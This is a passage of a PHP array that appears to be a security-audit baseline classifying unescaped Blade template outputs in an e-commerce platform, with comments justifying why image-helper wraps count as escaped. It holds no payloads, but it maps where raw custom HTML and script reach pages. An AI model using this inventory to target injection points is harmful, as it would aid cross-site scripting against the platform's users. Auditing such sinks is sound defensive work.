        'packages/workdo/LandingPage/src/Resources/views/layouts/custompage.blade.php :: $testimonial->testimonials_designation' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/layouts/custompage.blade.php :: $testimonial->testimonials_title' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/layouts/dash_qr_scripts.blade.php :: json_encode(url(\'/\'))' => 'J',
        'packages/workdo/LandingPage/src/Resources/views/layouts/landingpage.blade.php :: $message' => 'F',
        'packages/workdo/LandingPage/src/Resources/views/layouts/landingpage.blade.php :: $setting[\'color\'] ?? \'linear-gradient(141.55deg, rgba(240, 244, 243, 0) 3.46%, #ffffff 99.86%)\'' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/layouts/landingpage.blade.php :: $settings[\'joinus_description\']' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/layouts/landingpage.blade.php :: $settings[\'joinus_heading\']' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/layouts/landingpage.blade.php :: $settings[\'plan_description\']' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/layouts/landingpage.blade.php :: $settings[\'plan_heading\']' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/layouts/landingpage.blade.php :: $settings[\'site_description\']' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/layouts/landingpage.blade.php :: $settings[\'topbar_notification_msg\']' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/layouts/landingpage.blade.php :: $value->description' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/layouts/marketplace.blade.php :: $admin_settings[\'custom_color\'] ?? \'theme-3\'' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/layouts/marketplace.blade.php :: $settings[\'all_rights_reserve_text\'] ?? \'\'' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/layouts/marketplace.blade.php :: $settings[\'all_rights_reserve_website_name\'] ?? \'\'' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/layouts/marketplace.blade.php :: $settings[\'all_rights_reserve_website_url\'] ?? \'\'' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/layouts/marketplace.blade.php :: $settings[\'footer_description\'] ?? \'\'' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/layouts/marketplace.blade.php :: $settings[\'joinus_description\'] ?? \'\'' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/layouts/marketplace.blade.php :: $settings[\'joinus_heading\'] ?? \'\'' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/layouts/marketplace.blade.php :: $settings[\'topbar_notification_msg\']' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/layouts/pricing.blade.php :: !empty($settings[\'faq_description\']) ? $settings[\'faq_description\'] : \'\'' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/layouts/pricing.blade.php :: !empty($settings[\'faq_heading\']) ? $settings[\'faq_heading\'] : \'\'' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/layouts/pricing.blade.php :: $value[\'review_description\']' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/layouts/pricing.blade.php :: $value[\'review_header_tag\']' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/layouts/pricing.blade.php :: $value[\'review_heading\']' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/layouts/pricing.blade.php :: $value[\'review_live_demo_button_text\']' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/layouts/pricing.blade.php :: $value[\'review_live_demo_link\']' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/layouts/pricing.blade.php :: NoCaptcha::display()' => 'L',
        'packages/workdo/LandingPage/src/Resources/views/layouts/pricing.blade.php :: NoCaptcha::renderJs()' => 'L',
        'packages/workdo/LandingPage/src/Resources/views/layouts/pricing.blade.php :: isset($value[\'faq_answer\']) ? $value[\'faq_answer\'] : \'\'' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/layouts/pricing.blade.php :: isset($value[\'faq_questions\']) ? $value[\'faq_questions\'] : \'\'' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/marketplace/index.blade.php :: $card[\'description\']' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/marketplace/index.blade.php :: $card[\'title\']' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/marketplace/index.blade.php :: $marketplace[\'addon_description\']' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/marketplace/index.blade.php :: $marketplace[\'addon_heading\']' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/marketplace/index.blade.php :: $marketplace[\'dedicated_theme_description\']' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/marketplace/index.blade.php :: $marketplace[\'dedicated_theme_heading\']' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/marketplace/index.blade.php :: $marketplace[\'pricing_plan_description\']' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/marketplace/index.blade.php :: $marketplace[\'pricing_plan_heading\']' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/marketplace/index.blade.php :: $marketplace[\'product_main_description\']' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/marketplace/index.blade.php :: $marketplace[\'whychoose_description\']' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/marketplace/index.blade.php :: $marketplace[\'whychoose_heading\']' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/marketplace/index.blade.php :: $value[\'dedicated_theme_section_description\']' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/marketplace/index.blade.php :: $value[\'dedicated_theme_section_heading\']' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/marketplace/index.blade.php :: $value[\'title\']' => 'M',
        'packages/workdo/LotteryPrizes/src/resources/views/admin/lottery-order/shippinglabel.blade.php :: DNS1D::getBarcodeHTML($order->product_order_id, \'C128\')' => 'L',
        'packages/workdo/LotteryPrizes/src/resources/views/theme/lottery_product_detail.blade.php :: strip_tags($product->description)' => 'S',
        'packages/workdo/LotteryPrizes/src/resources/views/theme/lottery_product_detail.blade.php :: strip_tags($product->detail) ?? \'\'' => 'S',
        'packages/workdo/LotteryPrizes/src/resources/views/theme/lottery_product_detail.blade.php :: strip_tags($product->specification) ?? \'\'' => 'S',
        'packages/workdo/LotteryPrizes/src/resources/views/theme/product_slider.blade.php :: currency_format_with_sym($lottery->ticket_price ?? 0)' => 'E',
        'packages/workdo/Marketing/src/resources/views/appointments/add_note.blade.php :: $appointment->note' => 'M',
        'packages/workdo/Marketing/src/resources/views/card/theme1/index.blade.php :: $script' => 'C',
        'packages/workdo/Marketing/src/resources/views/card/theme1/index.blade.php :: stripslashes($custom_html)' => 'C',
        'packages/workdo/Marketing/src/resources/views/card/theme10/index.blade.php :: $script' => 'C',
        'packages/workdo/Marketing/src/resources/views/card/theme10/index.blade.php :: stripslashes($custom_html)' => 'C',
        'packages/workdo/Marketing/src/resources/views/card/theme11/index.blade.php :: $script' => 'C',
        'packages/workdo/Marketing/src/resources/views/card/theme11/index.blade.php :: stripslashes($custom_html)' => 'C',
        'packages/workdo/Marketing/src/resources/views/card/theme12/index.blade.php :: $script' => 'C',
        'packages/workdo/Marketing/src/resources/views/card/theme12/index.blade.php :: stripslashes($custom_html)' => 'C',
        'packages/workdo/Marketing/src/resources/views/card/theme13/index.blade.php :: $script' => 'C',
        'packages/workdo/Marketing/src/resources/views/card/theme13/index.blade.php :: stripslashes($custom_html)' => 'C',
        'packages/workdo/Marketing/src/resources/views/card/theme14/index.blade.php :: $script' => 'C',
        'packages/workdo/Marketing/src/resources/views/card/theme14/index.blade.php :: stripslashes($custom_html)' => 'C',
        'packages/workdo/Marketing/src/resources/views/card/theme15/index.blade.php :: $script' => 'C',
        'packages/workdo/Marketing/src/resources/views/card/theme15/index.blade.php :: stripslashes($custom_html)' => 'C',
        'packages/workdo/Marketing/src/resources/views/card/theme16/index.blade.php :: $script' => 'C',
        'packages/workdo/Marketing/src/resources/views/card/theme16/index.blade.php :: stripslashes($custom_html)' => 'C',
        'packages/workdo/Marketing/src/resources/views/card/theme17/index.blade.php :: $script' => 'C',
        'packages/workdo/Marketing/src/resources/views/card/theme17/index.blade.php :: stripslashes($custom_html)' => 'C',
        'packages/workdo/Marketing/src/resources/views/card/theme18/index.blade.php :: $script' => 'C',
        'packages/workdo/Marketing/src/resources/views/card/theme18/index.blade.php :: stripslashes($custom_html)' => 'C',
        'packages/workdo/Marketing/src/resources/views/card/theme19/index.blade.php :: $script' => 'C',
        'packages/workdo/Marketing/src/resources/views/card/theme19/index.blade.php :: stripslashes($custom_html)' => 'C',
        'packages/workdo/Marketing/src/resources/views/card/theme2/index.blade.php :: $company_setting[\'customjs\']' => 'C',
        'packages/workdo/Marketing/src/resources/views/card/theme2/index.blade.php :: $message' => 'F',
        'packages/workdo/Marketing/src/resources/views/card/theme2/index.blade.php :: $script' => 'C',
        'packages/workdo/Marketing/src/resources/views/card/theme2/index.blade.php :: $store->industry' => 'E',
        'packages/workdo/Marketing/src/resources/views/card/theme2/index.blade.php :: json_encode($a)' => 'J',
        'packages/workdo/Marketing/src/resources/views/card/theme2/index.blade.php :: stripslashes($custom_html)' => 'C',
        'packages/workdo/Marketing/src/resources/views/card/theme20/index.blade.php :: $script' => 'C',
        'packages/workdo/Marketing/src/resources/views/card/theme20/index.blade.php :: stripslashes($custom_html)' => 'C',
        'packages/workdo/Marketing/src/resources/views/card/theme21/index.blade.php :: stripslashes($custom_html)' => 'C',
        'packages/workdo/Marketing/src/resources/views/card/theme3/index.blade.php :: $script' => 'C',
        'packages/workdo/Marketing/src/resources/views/card/theme3/index.blade.php :: stripslashes($custom_html)' => 'C',
        'packages/workdo/Marketing/src/resources/views/card/theme4/index.blade.php :: $script' => 'C',
        'packages/workdo/Marketing/src/resources/views/card/theme4/index.blade.php :: stripslashes($custom_html)' => 'C',
        'packages/workdo/Marketing/src/resources/views/card/theme5/index.blade.php :: $script' => 'C',
        'packages/workdo/Marketing/src/resources/views/card/theme5/index.blade.php :: stripslashes($custom_html)' => 'C',
        'packages/workdo/Marketing/src/resources/views/card/theme6/index.blade.php :: $script' => 'C',
        'packages/workdo/Marketing/src/resources/views/card/theme6/index.blade.php :: stripslashes($custom_html)' => 'C',
        'packages/workdo/Marketing/src/resources/views/card/theme7/index.blade.php :: $script' => 'C',
        'packages/workdo/Marketing/src/resources/views/card/theme7/index.blade.php :: stripslashes($custom_html)' => 'C',
        'packages/workdo/Marketing/src/resources/views/card/theme8/index.blade.php :: $script' => 'C',
        'packages/workdo/Marketing/src/resources/views/card/theme8/index.blade.php :: stripslashes($custom_html)' => 'C',
        'packages/workdo/Marketing/src/resources/views/card/theme9/index.blade.php :: $script' => 'C',
        'packages/workdo/Marketing/src/resources/views/card/theme9/index.blade.php :: stripslashes($custom_html)' => 'C',
        'packages/workdo/Marketing/src/resources/views/contacts/add_note.blade.php :: $contact->note' => 'M',
        'packages/workdo/Marketing/src/resources/views/layouts/theme_script.blade.php :: $message' => 'F',
        'packages/workdo/Marketing/src/resources/views/layouts/theme_script.blade.php :: Appoinment::Marketing(\'customjs\')' => 'C',
        'packages/workdo/Marketing/src/resources/views/layouts/theme_script.blade.php :: json_encode($a)' => 'J',
        'packages/workdo/PDFVouchers/src/resources/views/mail_setting/coupen_mail.blade.php :: $data[\'content\']' => 'M',
        'packages/workdo/ProductAffiliate/src/resources/views/pages/tabs_view.blade.php :: $setting->guideline' => 'M',
        'packages/workdo/ProductBarCode/src/resources/views/pages/qrcode.blade.php :: DNS1D::getBarcodeHTML($code, $barcode_type, 1, 30, $barcode_color)' => 'E',
        'packages/workdo/ProductCatelog/src/resources/views/product-catelog/send_email.blade.php :: $product->description' => 'R',
        'packages/workdo/ProductCompare/src/resources/views/pages/product_compare.blade.php :: $product->description' => 'R',
        'packages/workdo/ProductCompare/src/resources/views/pages/product_compare.blade.php :: \\App\\Models\\Product::getProductPrice($product, $store)' => 'V',
        'packages/workdo/ProductReview/src/resources/views/product-review/create.blade.php :: $category[\'name\']' => 'E',
        'packages/workdo/ProductReview/src/resources/views/product-review/edit.blade.php :: $cat[\'name\']' => 'E',
        'packages/workdo/ProductsPDF/src/resources/views/pdf/product_pdf.blade.php :: DNS2D::getBarcodeHTML(url($store->slug.\'/product/\'.($product->slug ?? \'\')), "QRCODE",2,2)' => 'L',
        'packages/workdo/ProductsPDF/src/resources/views/pdf/product_pdf.blade.php :: strip_tags($product->description)' => 'S',
        'packages/workdo/ProductsPDF/src/resources/views/pdf/product_pdf.blade.php :: strip_tags($product->detail)' => 'S',
        'packages/workdo/ProductsPDF/src/resources/views/pdf/product_pdf.blade.php :: strip_tags($product->specification)' => 'S',
        'packages/workdo/ReviewReminder/src/resources/views/review/order_review.blade.php :: $message' => 'F',
        'packages/workdo/SkipCart/src/resources/views/theme/skip_cart_button.blade.php :: json_encode($button_link)' => 'J',
        'packages/workdo/SkipCart/src/resources/views/theme/skip_cart_button.blade.php :: json_encode($checkout_setting)' => 'J',
        'packages/workdo/SkipCart/src/resources/views/theme/sticky-checkout-view.blade.php :: \\App\\Models\\ProductVariant::variantlist($item->variant_id)' => 'E',
        'packages/workdo/SkipCart/src/resources/views/theme/sticky-product-list.blade.php :: \\App\\Models\\ProductVariant::variantlist($item->variant_id)' => 'E',
        'packages/workdo/SpinToWinReward/src/resources/views/theme/create.blade.php :: $labelsJson' => 'J',
        'packages/workdo/TawktoMessenger/src/resources/views/pages/widget.blade.php :: $setting[\'tawk_to_messenger\'] ?? \'\'' => 'C',
        'packages/workdo/Wizzchat/src/resources/views/pages/widget.blade.php :: $setting[\'wizzchat_messenger\'] ?? \'\'' => 'C',
        'resources/views/auth/forgot-password.blade.php :: NoCaptcha::display((isset($adminSetting[\'cust_darklayout\']) && $adminSetting[\'cust_darklayout\'] == \'on\')? [\'data-theme\' => \'dark\'] : [])' => 'L',
        'resources/views/auth/forgot-password.blade.php :: NoCaptcha::renderJs()' => 'L',
        'resources/views/auth/login.blade.php :: NoCaptcha::display((isset($adminSetting[\'cust_darklayout\']) && $adminSetting[\'cust_darklayout\'] == \'on\') ? [\'data-theme\' => \'dark\'] : [])' => 'L',
        'resources/views/auth/login.blade.php :: NoCaptcha::renderJs()' => 'L',
        'resources/views/auth/register.blade.php :: NoCaptcha::display((isset($adminSetting[\'cust_darklayout\']) && $adminSetting[\'cust_darklayout\'] == \'on\') ? [\'data-theme\' => \'dark\'] : [])' => 'L',
        'resources/views/auth/register.blade.php :: NoCaptcha::renderJs()' => 'L',
        'resources/views/auth/reset-password.blade.php :: NoCaptcha::display((isset($adminSetting[\'cust_darklayout\']) && $adminSetting[\'cust_darklayout\'] == \'on\') ? [\'data-theme\' => \'dark\'] : [])' => 'L',
        'resources/views/auth/reset-password.blade.php :: NoCaptcha::renderJs()' => 'L',
        'resources/views/auth/verify-email.blade.php :: NoCaptcha::display((isset($adminSetting[\'cust_darklayout\']) && $adminSetting[\'cust_darklayout\'] == \'on\') ? [\'data-theme\' => \'dark\'] : [])' => 'L',
        'resources/views/auth/verify-email.blade.php :: NoCaptcha::renderJs()' => 'L',
        'resources/views/category/create.blade.php :: $category[\'name\']' => 'E',
        'resources/views/category/edit.blade.php :: $cat[\'name\']' => 'E',
        'resources/views/components/dashboard-card.blade.php :: $icon' => 'S',
        'resources/views/components/product-card.blade.php :: \\App\\Models\\Product::ProductcardButton($store->slug, $product)' => 'V',
        'resources/views/components/product-card.blade.php :: \\App\\Models\\Product::actionLinks( $store, $product)' => 'V',
        'resources/views/components/product-card.blade.php :: \\App\\Models\\Product::getProductPrice($product, $store)' => 'V',
        'resources/views/components/product-card.blade.php :: \\App\\Models\\Product::productSalesPage( $store->slug, $product->id, false)' => 'V',
        'resources/views/components/product-card.blade.php :: storefront_webp_source($product->cover_image_path, \\App\\Support\\Storefront\\StorefrontImageSizes::PRODUCT_CARD, $product->store_id)' => 'E',
        'resources/views/components/ss/chip.blade.php :: $ssChipStyle' => 'S',
        'resources/views/customer/grid.blade.php :: json_encode($ssFilterLabels, JSON_UNESCAPED_UNICODE)' => 'J',
        'resources/views/customer/index.blade.php :: json_encode($ssFilterLabels, JSON_UNESCAPED_UNICODE)' => 'J',
        'resources/views/dashboard.blade.php :: QrCode::generate($theme_url)' => 'L',
        'resources/views/dashboard.blade.php :: json_encode($theme_url)' => 'J',
        'resources/views/email/common_email_template.blade.php :: $content' => 'R',
        'resources/views/email/common_email_template.blade.php :: $mail_header' => 'R',
        'resources/views/finance/index.blade.php :: json_encode($currentSearchValue, JSON_HEX_TAG | JSON_HEX_AMP | JSON_HEX_APOS | JSON_HEX_QUOT)' => 'J',
        'resources/views/finance/index.blade.php :: json_encode($currentSearchValueHtml, JSON_HEX_TAG | JSON_HEX_AMP | JSON_HEX_APOS | JSON_HEX_QUOT)' => 'J',
        'resources/views/front_end/Auth/forgot-password.blade.php :: $themeSettings[\'forgot_password_back_description\'] ?? __(\'Remember your password?\')' => 'T',
        'resources/views/front_end/Auth/forgot-password.blade.php :: $themeSettings[\'forgot_password_description\'] ?? __(\'Enter your email to receive a password reset link.\')' => 'T',
        'resources/views/front_end/Auth/login.blade.php :: $themeSettings[\'login_description\'] ?? __(\'Welcome back! Sign in to your account to continue.\')' => 'T',
        'resources/views/front_end/Auth/login.blade.php :: $themeSettings[\'login_register_description\'] ?? __("Don\'t have an account?")' => 'T',
        'resources/views/front_end/Auth/register.blade.php :: $themeSettings[\'register_description\'] ?? __(\'Join FreshMart for a seamless shopping experience\')' => 'T',
        'resources/views/front_end/Auth/register.blade.php :: $themeSettings[\'register_login_description\'] ?? __(\'Already have an account?\')' => 'T',
        'resources/views/front_end/Auth/register.blade.php :: $themeSettings[\'register_terms\'] ?? ""' => 'T',
        'resources/views/front_end/Auth/reset-password.blade.php :: $themeSettings[\'reset_password_description\'] ?? __(\'Enter your email to receive a password reset link.\')' => 'T',
        'resources/views/front_end/common/checkout/checkout_form.blade.php :: $page_json->checkout_page->section->button->text ?? __(\'Back to Shop\')' => 'T',
        'resources/views/front_end/common/checkout/checkout_form.blade.php :: $page_json->checkout_page->section->title->text ?? __(\'Checkout\')' => 'T',
        'resources/views/front_end/common/offer.blade.php :: \\App\\Models\\Product::getProductPrice($item, $store)' => 'V',
        'resources/views/front_end/hooks/product_price.blade.php :: currency_format_with_sym(0, $store->id)' => 'E',
        'resources/views/front_end/hooks/product_price.blade.php :: currency_format_with_sym(\\App\\Models\\Product::ProductPrice($slug, $product->id,$product->variant_id,$product->price), $store->id)' => 'E',
        'resources/views/front_end/hooks/product_price.blade.php :: currency_format_with_sym(\\App\\Models\\Product::ProductPrice($slug, $product->id,$product->variant_id,$product->sale_price), $store->id)' => 'E',
        'resources/views/front_end/hooks/product_price.blade.php :: currency_format_with_sym(\\App\\Models\\Product::ProductPrice($slug, $product->id,$product->variant_id,($product->sale_price ?? $product->price)), $store->id)' => 'E',
        'resources/views/front_end/jQueryRoute.blade.php :: $storejs' => 'C',
        'resources/views/front_end/layouts/app.blade.php :: $script' => 'C',
        'resources/views/front_end/layouts/app.blade.php :: $storecss ?? \'\'' => 'C',
        'resources/views/front_end/layouts/app.blade.php :: metaKeywordSetting($metakeyword ?? null,$metadesc ?? null,$metaimage ?? null,$slug)' => 'E',
        'resources/views/front_end/pages/about.blade.php :: $abouts_counter->content' => 'T',
        'resources/views/front_end/pages/about.blade.php :: $abouts_counter->content ?? __("Brand Partners")' => 'T',
        'resources/views/front_end/pages/about.blade.php :: $themeSettings[\'abouts_us_full_description\'] ?? __("We believe everyone deserves access to high-quality, cutting-edge technology built with sustainable manufacturing practices. Our mission is to make premium electronics more accessible while supporting ethical manufacturers and reducing environmental impact.")' => 'T',
        'resources/views/front_end/pages/about.blade.php :: $themeSettings[\'abouts_us_full_description_second\'] ?? __("At the heart of everything we do is a passion for creating smarter, more sustainable technology solutions that elevate everyday life. We’re redefining what it means to own electronics by focusing on innovation, accessibility, and environmental responsibility.")' => 'T',
        'resources/views/front_end/pages/account.blade.php :: $themeSettings[\'account_dashboard_description\'] ?? \'\'' => 'T',
        'resources/views/front_end/pages/account.blade.php :: $themeSettings[\'account_detail_pwd_note\'] ?? \'\'' => 'T',
        'resources/views/front_end/pages/article.blade.php :: $blog->content' => 'R',
        'resources/views/front_end/pages/article.blade.php :: $blog->short_description ?? "It is a long established fact that a reader will be distracted by the readable content of a page when looking at its layout."' => 'R',
        'resources/views/front_end/pages/article.blade.php :: $blog->short_description ?? \'Beginner\\\'s Guide to Keeping Fruits and Veggies Fresh\'' => 'R',
        'resources/views/front_end/pages/cart-list-sidebar.blade.php :: \\App\\Models\\Product::ManageCartPrice($product, $store)' => 'V',
        'resources/views/front_end/pages/cart-list-sidebar.blade.php :: \\App\\Models\\ProductVariant::variantlist($product->variant_id)' => 'E',
        'resources/views/front_end/pages/cart-list.blade.php :: \\App\\Models\\Product::ManageCartListPrice($product, $store)' => 'V',
        'resources/views/front_end/pages/cart-list.blade.php :: \\App\\Models\\ProductVariant::variantlist($product->variant_id)' => 'E',
        'resources/views/front_end/pages/checkout-cart-list.blade.php :: \\App\\Models\\Product::ManageCheckoutPrice($product, $store)' => 'V',
        'resources/views/front_end/pages/checkout-cart-list.blade.php :: \\App\\Models\\ProductVariant::variantlist($product->variant_id)' => 'E',
        'resources/views/front_end/pages/contact.blade.php :: $themeSettings[\'contact_us_map_location\']' => 'T',
        'resources/views/front_end/pages/error.blade.php :: $themeSettings[\'error_description\'] ?? __("We couldn\'t find the page you\'re looking for. The page may have moved, or it might no longer be available.")' => 'T',
        'resources/views/front_end/pages/order-complete.blade.php :: $themeSettings[\'order_cmp_description\'] ?? __("Your order has been successfully processed! We\'ve sent you an email confirmation. Our team will reach out if we need any additional information.")' => 'T',
        'resources/views/front_end/pages/order-detail.blade.php :: \\App\\Models\\ProductVariant::variantlist($item[\'variant_id\'])' => 'E',
        'resources/views/front_end/pages/order_list_filter.blade.php :: \\App\\Models\\ProductVariant::variantlist($product[\'variant_id\'])' => 'E',
        /* P03-A-03 / GAP-274, 2026-12-13 -- the sixth fixed-width line thumbnail. Same `E` and same
           reason as the other eighteen `storefront_webp_source()` wraps. The path here comes out of
           the ORDER's `product_json` rather than off a product row, which changes nothing about the
           escaping: the helper percent-encodes each segment and passes the finished URL through
           `e()` whatever the source of the string. */
        'resources/views/front_end/pages/order_list_filter.blade.php :: storefront_webp_source($product[\'image\'] ?? null, \\App\\Support\\Storefront\\StorefrontImageSizes::LINE_THUMBNAIL, $store->id ?? null)' => 'E',
        'resources/views/front_end/pages/page.blade.php :: $page->page_content' => 'R',
        'resources/views/front_end/pages/privacy-policy.blade.php :: $section->summernote ?? \'\'' => 'R',
        'resources/views/front_end/pages/privacy-policy.blade.php :: $themeSettings[\'privacy_policy_note\'] ?? __(\'This Privacy Policy explains how we collect, use, and protect your personal information.\')' => 'T',
        'resources/views/front_end/pages/product-detail.blade.php :: $product->description' => 'R',
        'resources/views/front_end/pages/product-detail.blade.php :: \\App\\Models\\Product::ProductcardButton($slug, $product)' => 'V',
        'resources/views/front_end/pages/product-detail.blade.php :: \\App\\Models\\Product::getProductPrice($product, $store)' => 'V',
        /* P03-A-03 / GAP-274 second half, 2026-12-13 -- the five FIXED-WIDTH thumbnails on the cart
           journey. Same disposition and same pin as the four product-surface wraps below and the
           four product cards: `storefront_webp_source()` escapes every URL it builds with `e()`
           after percent-encoding each path segment, and `StorefrontResponsiveImageRendersTest`
           drives a hostile stored directory through it in both directions -- including that each
           srcset candidate is still ONE candidate, which an HTML-escaping assertion cannot see. */
        'resources/views/front_end/common/wish_list.blade.php :: storefront_webp_source($wishlist->ProductData->cover_image_path ?? null, \\App\\Support\\Storefront\\StorefrontImageSizes::LINE_THUMBNAIL, $store->id ?? null)' => 'E',
        'resources/views/front_end/pages/cart-list-sidebar.blade.php :: storefront_webp_source($product->image, \\App\\Support\\Storefront\\StorefrontImageSizes::DRAWER_THUMBNAIL, $store->id ?? null)' => 'E',
        'resources/views/front_end/pages/cart-list.blade.php :: storefront_webp_source($product->image, \\App\\Support\\Storefront\\StorefrontImageSizes::LINE_THUMBNAIL, $store->id ?? null)' => 'E',
        'resources/views/front_end/pages/checkout-cart-list.blade.php :: storefront_webp_source($product->image, \\App\\Support\\Storefront\\StorefrontImageSizes::LINE_THUMBNAIL, $store->id ?? null)' => 'E',
        /* THE TWO COLLECTION GRIDS, `E` for the same reason as the nineteen wraps around
           them and recorded here rather than left to the shape rule: these are the first
           `storefront_webp_source()` sites whose `sizes` is a VIEWPORT FRACTION rather than a
           fixed width, and a reader checking whether that changed the escaping should find the
           question already asked. It does not -- the helper percent-encodes each path segment
           and `e()`s the whole URL it builds, and the `sizes` string never reaches the path.
           The constants are class constants, so no request byte reaches either attribute. */
        'resources/views/front_end/pages/collection-list.blade.php :: storefront_webp_source($category->image_path, \\App\\Support\\Storefront\\StorefrontImageSizes::COLLECTION_FEATURE_TILE, $store->id ?? null)' => 'E',
        'resources/views/front_end/pages/collection-list.blade.php :: storefront_webp_source($category->image_path, \\App\\Support\\Storefront\\StorefrontImageSizes::COLLECTION_TILE, $store->id ?? null)' => 'E',
        'resources/views/front_end/partials/complement-rail.blade.php :: storefront_webp_source($ssSuggestedProduct->cover_image_path ?? null, \\App\\Support\\Storefront\\StorefrontImageSizes::COMPLEMENT_THUMBNAIL, $store->id ?? null)' => 'E',
        'resources/views/front_end/pages/product-detail.blade.php :: storefront_webp_source($item->image_path, \\App\\Support\\Storefront\\StorefrontImageSizes::PRODUCT_MAIN, $product->store_id)' => 'E',
        'resources/views/front_end/pages/product-detail.blade.php :: storefront_webp_source($item->image_path, \\App\\Support\\Storefront\\StorefrontImageSizes::PRODUCT_THUMBNAIL, $product->store_id)' => 'E',
        'resources/views/front_end/pages/product-detail.blade.php :: storefront_webp_source($product->cover_image_path, \\App\\Support\\Storefront\\StorefrontImageSizes::PRODUCT_MAIN, $product->store_id)' => 'E',
        'resources/views/front_end/pages/product-detail.blade.php :: storefront_webp_source($product->cover_image_path, \\App\\Support\\Storefront\\StorefrontImageSizes::PRODUCT_THUMBNAIL, $product->store_id)' => 'E',
        'resources/views/front_end/pages/product-list.blade.php :: $ssGridHtml ?? \'\'' => 'V',
        'resources/views/front_end/pages/refund_order.blade.php :: \\App\\Models\\Product::ManageProductPrice($item, $store)' => 'V',
        'resources/views/front_end/pages/refund_order.blade.php :: \\App\\Models\\ProductVariant::variantlist($item[\'variant_id\'])' => 'E',
        'resources/views/front_end/pages/terms-condition.blade.php :: $item->summernote ?? \'\'' => 'R',
        'resources/views/front_end/pages/track-order.blade.php :: $themeSettings[\'track_form_description\'] ?? \'\'' => 'T',
        'resources/views/front_end/partials/complement-rail.blade.php :: \\App\\Models\\Product::getProductPrice($ssSuggestedProduct, $store)' => 'V',
        'resources/views/front_end/pages/wishlist.blade.php :: $ssFavouritesHtml ?? \'\'' => 'V',
        'resources/views/front_end/sections/order_detail.blade.php :: \\App\\Models\\Product::ManageProductPrice($item, $store)' => 'V',
        'resources/views/front_end/sections/order_view.blade.php :: json_encode($order[\'product\'])' => 'J',
        'resources/views/front_end/theme_common_table.blade.php :: $product->detail' => 'R',
        'resources/views/front_end/theme_common_table.blade.php :: $product->specification' => 'R',
        'resources/views/layouts/app.blade.php :: isset($setting[\'storecss\']) ? $setting[\'storecss\'] : \'\'' => 'C',
        'resources/views/layouts/app.blade.php :: isset($setting[\'storejs\']) ? $setting[\'storejs\'] : \'\'' => 'C',
        'resources/views/marketplace/pricing.blade.php :: NoCaptcha::display()' => 'L',
        'resources/views/marketplace/pricing.blade.php :: NoCaptcha::renderJs()' => 'L',
        'resources/views/order/shippinglabel.blade.php :: DNS1D::getBarcodeHTML($order[\'order_id\'], \'C128\')' => 'L',
        'resources/views/order/show.blade.php :: $admin_payment_setting[\'bank_transfer\']' => 'R',
        'resources/views/partision/sidebar.blade.php :: getMenu()' => 'V',
        'resources/views/partision/sidebar.blade.php :: getSideMenu()' => 'V',
        'resources/views/payment/khalti.blade.php :: json_encode(config(\'app.url\'))' => 'J',
        'resources/views/plans/index.blade.php :: strip_tags($plan->description)' => 'S',
        'resources/views/plans/stripe.blade.php :: $admin_payments_details[\'bank_transfer\']' => 'R',
        'resources/views/plans/stripe.blade.php :: $admin_payments_details[\'stripe_publishable_key\']' => 'S',
        'resources/views/plans/stripe.blade.php :: app()->getLocale()' => 'S',
        'resources/views/plans/stripe.blade.php :: json_encode(config(\'app.url\'))' => 'J',
        'resources/views/platform/contact.blade.php :: $detail[\'lines\'] ? nl2br(e($detail[\'value\'])) : e($detail[\'value\'])' => 'E',
        'resources/views/platform/docs/article.blade.php :: $html' => 'E',
        'resources/views/pos/create.blade.php :: $details[\'customer\'][\'details\']' => 'E',
        'resources/views/pos/create.blade.php :: $details[\'customer\'][\'shippdetails\']' => 'E',
        'resources/views/pos/create.blade.php :: $details[\'user\'][\'details\']' => 'E',
        'resources/views/pos/create.blade.php :: $value[\'tax\']' => 'E',
        'resources/views/pos/printview.blade.php :: $details[\'user\'][\'details\']' => 'E',
        'resources/views/pos/printview.blade.php :: $value[\'tax\']' => 'E',
        'resources/views/pos/printview.blade.php :: isset($details[\'customer\'][\'name\']) ? \'\' : $details[\'customer\'][\'details\']' => 'E',
        'resources/views/pos/printview.blade.php :: isset($details[\'store\'][\'details\']) ? \'Store Name: \' . $details[\'store\'][\'details\'] : \'\'' => 'E',
        'resources/views/product/create.blade.php :: $category[\'name\']' => 'E',
        'resources/views/product/edit.blade.php :: $cat[\'name\']' => 'E',
        'resources/views/reports/order_country_Report.blade.php :: json_encode($formattedData)' => 'J',
        'resources/views/superadmin/dashboard.blade.php :: json_encode($chartData[\'data\'])' => 'J',
        'resources/views/superadmin/dashboard.blade.php :: json_encode($chartData[\'label\'])' => 'J',
        'resources/views/testimonial/create.blade.php :: $category[\'name\']' => 'E',
